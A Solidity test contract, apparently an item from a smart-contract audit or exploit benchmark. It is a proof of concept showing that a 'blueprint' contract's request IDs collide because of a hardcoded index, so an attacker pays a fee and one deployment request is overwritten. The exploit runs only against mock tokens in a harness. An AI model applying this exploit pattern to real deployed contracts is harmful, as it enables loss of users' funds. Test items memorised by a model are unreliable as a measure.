// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L03_r1 is ExhibitHarness {
    bytes32 private constant PID = bytes32(uint256(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980));
    string private constant PROPOSAL = "base64Proposal";
    string private constant URL1 = "https://server-one.example";
    string private constant URL2 = "https://server-two.example";
    uint256 private constant COST = 100e18;

    address private attacker;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        attacker = vm.addr(0xA11CE);
        mockToken.mint(attacker, 1000e18);

        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(attacker);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
    }

    function exploit() internal override {
        _setup();

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(PID, PROPOSAL, URL1);
        bytes32 req2 = blueprint.createAgentWithToken(PID, PROPOSAL, address(0), URL2, address(mockToken));
        vm.stopPrank();

        assertEq(req1, req2, "request IDs should collide due to hardcoded index 0");
        assertEq(mockToken.balanceOf(attacker), 1000e18 - COST, "attacker paid the create-agent fee");
        assertEq(blueprint.getLatestDeploymentRequestID(attacker), req1, "only one request remains");
    }
}
